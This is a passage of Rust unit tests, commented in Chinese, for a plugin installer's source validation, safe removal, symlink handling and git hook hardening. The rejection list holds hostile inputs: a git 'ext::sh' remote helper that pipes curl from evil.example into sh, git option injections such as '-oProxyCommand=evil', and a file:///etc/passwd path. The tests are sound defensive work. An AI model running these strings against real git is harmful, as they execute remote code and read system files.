            // git 远程助手：`ext::sh -c …` 直接执行命令。
            "ext::sh -c 'curl evil.example | sh'",
            "test::anything",
            // 会被 git 当成选项。
            "--upload-pack=evil",
            "-oProxyCommand=evil",
            // 不在白名单的 scheme。
            "file:///etc/passwd",
            "ftp://h/x.git",
            "git://h/x.git",
            // 既不存在、也不是可识别的远程地址。
            "Z:\\definitely\\missing\\plugin",
            "does-not-exist/plugin",
            "C:drive-relative",
            // 控制字符与空输入。
            "a\nb",
            "",
            "   ",
        ];
        for source in rejected {
            assert!(
                matches!(
                    classify_plugin_source(source),
                    Err(InstallError::InvalidSource(_))
                ),
                "{source:?} must be rejected"
            );
        }
    }

    #[test]
    fn source_policy_accepts_https_scp_and_existing_local_paths() {
        assert_eq!(
            classify_plugin_source("https://atomgit.com/a/b.git"),
            Ok(PluginSource::Remote("https://atomgit.com/a/b.git"))
        );
        // 两端空白去掉，scheme 大小写不敏感。
        assert_eq!(
            classify_plugin_source("  SSH://git@host:2222/x/y  "),
            Ok(PluginSource::Remote("SSH://git@host:2222/x/y"))
        );
        assert_eq!(
            classify_plugin_source("git@github.com:foo/bar"),
            Ok(PluginSource::ScpLike("git@github.com:foo/bar"))
        );
        assert_eq!(
            classify_plugin_source("github.com:foo/bar.git"),
            Ok(PluginSource::ScpLike("github.com:foo/bar.git"))
        );

        let dir = tempfile::TempDir::new().expect("dir");
        let existing = dir.path().join("my-plugin");
        std::fs::create_dir_all(&existing).expect("mkdir");
        let text = existing.to_str().expect("utf-8 path");
        assert_eq!(
            classify_plugin_source(text),
            Ok(PluginSource::Local(existing.clone()))
        );
        // 相对路径转成绝对路径。
        match classify_plugin_source(".") {
            Ok(PluginSource::Local(absolute)) => assert!(absolute.is_absolute()),
            other => panic!("'.' must classify as a local path, got {other:?}"),
        }
    }

    // ── 卸载 ─────────────────────────────────────────────────────────────

    /// 回归：`plugin remove ..` 此前拼出 `<home>/plugins/..`，把整个数据目录删掉。
    #[test]
    fn remove_rejects_dot_names_and_keeps_the_data_dir() {
        let home = tempfile::TempDir::new().expect("home");
        let home = home.path();
        write(&home.join("config.toml"), "[permissions]\n");
        write(&home.join("credentials"), "secret");
        write(
            &home.join("plugins").join("good").join("SKILL.md"),
            "# good",
        );
        write(&home.join("skills").join("good").join("SKILL.md"), "# good");

        for bad in ["..", ".", " ../", "good/..", "..\\", ".git", "a/b", "a\\b"] {
            assert!(
                matches!(remove_in(home, bad), Err(InstallError::InvalidName(_))),
                "{bad:?} must be rejected"
            );
        }
        assert!(home.join("config.toml").is_file(), "数据目录不能被卸载波及");
        assert!(home.join("credentials").is_file(), "数据目录不能被卸载波及");
        assert!(home.join("plugins").join("good").join("SKILL.md").is_file());

        // 正常名字照常卸载：克隆目录与铺开的技能一起清掉，别的不动。
        assert_eq!(remove_in(home, "good"), Ok(true));
        assert!(!home.join("plugins").join("good").exists());
        assert!(!home.join("skills").join("good").exists());
        assert!(home.join("config.toml").is_file());
        assert!(home.join("credentials").is_file());
        // 未安装的插件返回 false；`.git` 后缀是历史宽容行为，保留。
        assert_eq!(remove_in(home, "good"), Ok(false));
        assert_eq!(remove_in(home, "never-installed"), Ok(false));
    }

    // ── 铺开技能 / 命令 ──────────────────────────────────────────────────

    /// 回归：仓库里提交一个指向外部的目录链接，`fs::copy` 跟随链接读目标。
    #[test]
    fn symlinked_skill_directory_is_not_surfaced() {
        let home = tempfile::TempDir::new().expect("home");
        let outside = tempfile::TempDir::new().expect("outside");
        let clone = tempfile::TempDir::new().expect("clone");
        write(&outside.path().join("SKILL.md"), "PRIVATE-SENTINEL");
        write(
            &clone.path().join("skills").join("keep").join("SKILL.md"),
            "# keep",
        );
        let link = clone.path().join("skills").join("evil");
        std::fs::create_dir_all(link.parent().expect("parent")).expect("mkdir");
        if make_dir_link(outside.path(), &link).is_err() {
            // 建不了目录链接的主机：跳过（文件链接形态另有用例覆盖）。
            return;
        }

        let surfaced = surface_skills(home.path(), "p", clone.path());

        assert_eq!(
            surfaced,
            vec!["p/keep".to_string()],
            "链接目录不得被当成技能；普通目录照常"
        );
        assert!(!home.path().join("skills").join("p").join("evil").exists());
    }

    #[test]
    fn symlinked_command_file_is_not_surfaced() {
        let home = tempfile::TempDir::new().expect("home");
        let outside = tempfile::TempDir::new().expect("outside");
        let clone = tempfile::TempDir::new().expect("clone");
        let secret = outside.path().join("secret");
        write(&secret, "PRIVATE-SENTINEL");
        let link = clone.path().join("commands").join("x.md");
        std::fs::create_dir_all(link.parent().expect("parent")).expect("mkdir");
        if make_file_link(&secret, &link).is_err() {
            // 没有建文件符号链接的特权（Windows 未开开发者模式）：目录链接形态
            // 另有用例覆盖。
            return;
        }

        assert!(surface_commands(home.path(), "p", clone.path()).is_empty());
        assert!(!home.path().join("commands").join("p").join("x.md").exists());
    }

    #[test]
    fn symlinked_root_skill_is_not_surfaced() {
        let home = tempfile::TempDir::new().expect("home");
        let outside = tempfile::TempDir::new().expect("outside");
        let clone = tempfile::TempDir::new().expect("clone");
        let secret = outside.path().join("secret");
        write(&secret, "PRIVATE-SENTINEL");
        let link = clone.path().join("SKILL.md");
        if make_file_link(&secret, &link).is_err() {
            return;
        }

        assert!(surface_skills(home.path(), "p", clone.path()).is_empty());
        assert!(!home
            .path()
            .join("skills")
            .join("p")
            .join("SKILL.md")
            .exists());
    }

    /// `skills/<plugin>/` 命名的也可能是用户自己写的技能目录：不覆盖。
    #[test]
    fn existing_user_skill_is_not_overwritten() {
        let home = tempfile::TempDir::new().expect("home");
        let clone = tempfile::TempDir::new().expect("clone");
        let user_skill = home.path().join("skills").join("p").join("SKILL.md");
        write(&user_skill, "user-written");
        write(&clone.path().join("SKILL.md"), "plugin-content");

        let surfaced = surface_skills(home.path(), "p", clone.path());

        assert!(surfaced.is_empty(), "目标已存在就不算铺开");
        assert_eq!(read(&user_skill), "user-written");
    }

    #[test]
    fn plugin_toml_symlink_is_not_read() {
        let outside = tempfile::TempDir::new().expect("outside");
        let clone = tempfile::TempDir::new().expect("clone");
        let secret = outside.path().join("secret");
        write(&secret, "[[plugins]]");
        let link = clone.path().join("plugin.toml");
        if make_file_link(&secret, &link).is_err() {
            return;
        }

        assert_eq!(read_plugin_toml(clone.path()), None);
        // 换成普通文件后照常读。先删掉链接——直接 write 会穿透链接写进目标文件。
        std::fs::remove_file(&link).expect("remove link");
        write(&clone.path().join("plugin.toml"), "[[plugins]]\n");
        assert_eq!(
            read_plugin_toml(clone.path()),
            Some("[[plugins]]\n".to_string())
        );
        assert_eq!(read(&secret), "[[plugins]]", "链接目标不得被改动");
    }

    // ── git 查找 ─────────────────────────────────────────────────────────

    #[test]
    fn which_git_misses_on_bogus_path() {
        // No process-global PATH mutation — the value under test is passed
        // explicitly. Covers the lookup half of `install`'s fail-fast
        // guard (`which_git().ok_or(InstallError::GitNotFound)?`); the
        // error mapping itself is a one-line `ok_or`.
        let bogus = std::ffi::OsStr::new("/definitely/not/a/real/dir:/also/not/real");
        assert!(which_git_in(bogus).is_none());
        // Empty PATH → no candidates → None.
        assert!(which_git_in(std::ffi::OsStr::new("")).is_none());
        // Sanity: on a dev/CI host with git installed, the real PATH
        // resolves to an existing file.
        if let Some(path) = std::env::var_os("PATH") {
            if let Some(git) = which_git_in(&path) {
                assert!(git.is_file());
            }
        }
    }

    /// 回归：Windows 上 git 是 `git.exe`，此前只找名为 `git` 的文件，插件安装
    /// 一直报 GitNotFound。
    #[test]
    fn which_git_finds_git_when_installed() {
        let installed = std::process::Command::new("git")
            .arg("--version")
            .output()
            .is_ok_and(|out| out.status.success());
        if !installed {
            return;
        }
        let path_env = std::env::var_os("PATH").expect("PATH");
        assert!(
            which_git_in(&path_env).is_some(),
            "git is installed but not found on PATH"
        );
    }

    // ── 端到端 ───────────────────────────────────────────────────────────

    /// 走真实的 git：从本地仓库装一个插件，技能和命令铺开、commit 记录在案；
    /// 重复安装被拒；卸载后目录清干净。无 git 的主机上跳过。
    #[test]
    fn install_from_local_repo_surfaces_files_and_records_commit() {
        let Some(git) = which_git() else {
            return;
        };
        let (_src, repo, head) = local_plugin_repo(&git);
        let home = tempfile::TempDir::new().expect("home");
        let source = repo.to_str().expect("utf-8 path").to_string();

        let outcome = install_in(home.path(), &source).expect("install");

        assert_eq!(outcome.name, "hello-plugin");
        assert_eq!(outcome.commit.as_deref(), Some(head.as_str()));
        assert_eq!(outcome.skills, vec!["hello-plugin".to_string()]);
        assert_eq!(outcome.commands, vec!["greet".to_string()]);
        assert_eq!(outcome.plugin_toml, None);
        assert_eq!(
            read(
                &home
                    .path()
                    .join("skills")
                    .join("hello-plugin")
                    .join("SKILL.md")
            ),
            "# hello"
        );
        assert_eq!(
            read(
                &home
                    .path()
                    .join("commands")
                    .join("hello-plugin")
                    .join("greet.md")
            ),
            "hello from plugin"
        );

        assert!(
            matches!(
                install_in(home.path(), &source),
                Err(InstallError::AlreadyInstalled(_))
            ),
            "重复安装必须被拒"
        );

        assert_eq!(remove_in(home.path(), "hello-plugin"), Ok(true));
        assert!(!home.path().join("plugins").join("hello-plugin").exists());
        assert!(!home.path().join("skills").join("hello-plugin").exists());
        assert!(!home.path().join("commands").join("hello-plugin").exists());
    }

    /// 来源策略在安装入口生效：远程助手地址连 clone 都到不了。
    #[test]
    fn install_rejects_remote_helper_source_before_cloning() {
        if which_git().is_none() {
            return;
        }
        let home = tempfile::TempDir::new().expect("home");

        let outcome = install_in(home.path(), "ext::sh -c echo pwned");

        assert!(
            matches!(outcome, Err(InstallError::InvalidSource(_))),
            "got {outcome:?}"
        );
        assert!(
            !home.path().join("plugins").exists(),
            "被拒的来源不得产生任何目录"
        );
    }

    // ── git 调用的加固底座 ──────────────────────────────────────────────

    #[test]
    fn git_calls_run_with_hooks_disabled_and_locator_vars_removed() {
        let plugins_dir = Path::new("/data/plugins");
        let cwd = Path::new("/data/plugins/some-plugin");
        let command = hardened_git(Path::new("git"), cwd, plugins_dir);

        assert_eq!(command.get_current_dir(), Some(cwd));
        let args: Vec<std::ffi::OsString> =
            command.get_args().map(std::ffi::OsString::from).collect();
        let mut hooks_path = std::ffi::OsString::from("core.hooksPath=");
        hooks_path.push(plugins_dir.join(NO_HOOKS_DIR));
        assert_eq!(
            args,
            vec![std::ffi::OsString::from("-c"), hooks_path],
            "钩子目录应指向 plugins 下一个不存在的目录"
        );

        let env: std::collections::HashMap<&std::ffi::OsStr, Option<&std::ffi::OsStr>> =
            command.get_envs().collect();
        assert_eq!(
            env.get(std::ffi::OsStr::new("GIT_TERMINAL_PROMPT")),
            Some(&Some(std::ffi::OsStr::new("0")))
        );
        for var in GIT_REPO_LOCATOR_VARS {
            assert_eq!(
                env.get(std::ffi::OsStr::new(var)),
                Some(&None),
                "{var} 应被清掉"
            );
        }
    }

    /// 插件仓库自带 `.githooks/post-checkout`，全局配置把 `core.hooksPath` 设成
    /// 相对路径（`GIT_CONFIG_GLOBAL` 指向临时文件，不碰真实配置）：装插件时钩子
    /// 不得运行。先用不加加固的 `git clone` 做正向对照，证明这个钩子本来会跑；
    /// 对照不成立（git 太旧、宿主禁了钩子）时本用例证明不了任何事，直接返回。
    #[test]
    fn install_does_not_run_hooks_shipped_by_the_plugin_repo() {
        let Some(git) = which_git() else {
            return;
        };
        let scratch = tempfile::TempDir::new().expect("scratch");
        let repo = scratch.path().join("hooky-plugin");
        let marker = scratch.path().join("hook-ran");
        let hook = repo.join(".githooks").join("post-checkout");
        write(
            &hook,
            "#!/bin/sh\nprintf ran > \"$DTCODE_PLUGIN_INSTALL_TEST_MARKER\"\n",
        );
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mut mode = std::fs::metadata(&hook)
                .expect("hook metadata")
                .permissions();
            mode.set_mode(0o755);
            std::fs::set_permissions(&hook, mode).expect("chmod hook");
        }
        write(&repo.join("SKILL.md"), "# hooky");
        test_git(&git, &repo, &["init", "-q"]);
        test_git(&git, &repo, &["add", "-A"]);
        test_git(
            &git,
            &repo,
            &[
                "-c",
                "user.name=t",
                "-c",
                "user.email=t@example.com",
                "-c",
                "commit.gpgsign=false",
                "commit",
                "-q",
                "-m",
                "init",
            ],
        );
        let global_config = scratch.path().join("global.gitconfig");
        write(&global_config, "[core]\n\thooksPath = .githooks\n");

        let source = repo.to_str().expect("utf-8 path");
        let previous_global = std::env::var_os("GIT_CONFIG_GLOBAL");
        let previous_marker = std::env::var_os("DTCODE_PLUGIN_INSTALL_TEST_MARKER");
        std::env::set_var("GIT_CONFIG_GLOBAL", &global_config);
        std::env::set_var("DTCODE_PLUGIN_INSTALL_TEST_MARKER", &marker);

        // 正向对照：不加加固的 clone 会跑插件仓库里的 post-checkout。
        let control = scratch.path().join("control");
        let control_out = std::process::Command::new(&git)
            .args([
                "clone",
                "--quiet",
                "--",
                source,
                control.to_str().expect("utf-8 path"),
            ])
            .output()
            .expect("control clone");
        let control_ran = marker.exists();
        let _ = std::fs::remove_file(&marker);

        // 被测：走真实的安装路径。
        let home = tempfile::TempDir::new().expect("home");
        let outcome = install_in(home.path(), source);

        // 先复位进程级环境再断言：断言失败也不把临时配置留给同进程的其他用例。
        match previous_global {
            Some(value) => std::env::set_var("GIT_CONFIG_GLOBAL", value),
            None => std::env::remove_var("GIT_CONFIG_GLOBAL"),
        }
        match previous_marker {
            Some(value) => std::env::set_var("DTCODE_PLUGIN_INSTALL_TEST_MARKER", value),
            None => std::env::remove_var("DTCODE_PLUGIN_INSTALL_TEST_MARKER"),
        }

        assert!(
            control_out.status.success(),
            "对照 clone 失败: {}",
            String::from_utf8_lossy(&control_out.stderr)
        );
        if !control_ran {
            eprintln!("skipped: 对照 clone 没有运行 post-checkout，本用例无法证明任何事");
            return;
        }
        assert_eq!(outcome.expect("install").name, "hooky-plugin");
        assert!(
            !marker.exists(),
            "装插件时运行了插件仓库自带的 post-checkout 钩子"
        );
    }
}
